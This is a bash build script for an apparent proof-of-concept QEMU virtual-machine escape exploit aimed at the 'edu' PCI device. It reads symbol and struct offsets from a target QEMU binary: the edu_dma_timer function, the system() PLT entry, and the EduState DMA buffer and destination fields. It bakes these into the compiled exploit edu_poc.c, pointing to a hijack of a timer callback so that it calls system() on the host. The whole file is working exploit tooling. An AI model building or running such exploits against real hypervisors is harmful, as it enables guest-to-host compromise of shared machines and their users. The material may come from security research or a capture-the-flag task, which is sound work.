#!/usr/bin/env bash
set -euo pipefail

QEMU_BIN="${1:?usage: build.sh <qemu-system-x86_64> [output-binary]}"
OUT="${2:-$(cd "$(dirname "$0")" && pwd)/edu-poc}"

timer=$(nm "$QEMU_BIN" | awk '$3=="edu_dma_timer"{print $1}')
timer=$(sed 's/^0*//' <<<"$timer")
objdump_out=$(objdump -d "$QEMU_BIN")
plt=$(awk '/<system@plt>:/{print $1}' <<<"$objdump_out")
plt=$(sed 's/^0*//' <<<"$plt")
offs=$(gdb -batch \
  -ex 'printf "%ld %ld\n", (long)&((struct EduState*)0)->dma_buf, (long)&((struct EduState*)0)->dma.dst' \
  "$QEMU_BIN" | tail -1)
read -r dmabuf dmadst <<< "$offs"

[[ -n "$timer" && -n "$plt" && -n "$dmabuf" && -n "$dmadst" ]] || {
    echo "[build.sh] offset extraction failed: timer=$timer plt=$plt dmabuf=$dmabuf dmadst=$dmadst" >&2
    exit 1
}

echo "[build.sh] EDU_DMA_TIMER_OFF=0x$timer SYSTEM_PLT_OFF=0x$plt EDUSTATE_DMABUF_OFF=$dmabuf EDUSTATE_DMADST_OFF=$dmadst"
gcc -static -O2 -Wall \
    -DEDU_DMA_TIMER_OFF=0x$timer \
    -DSYSTEM_PLT_OFF=0x$plt \
    -DEDUSTATE_DMABUF_OFF=$dmabuf \
    -DEDUSTATE_DMADST_OFF=$dmadst \
    -o "$OUT" "$(cd "$(dirname "$0")" && pwd)/edu_poc.c"
echo "[build.sh] wrote $OUT"
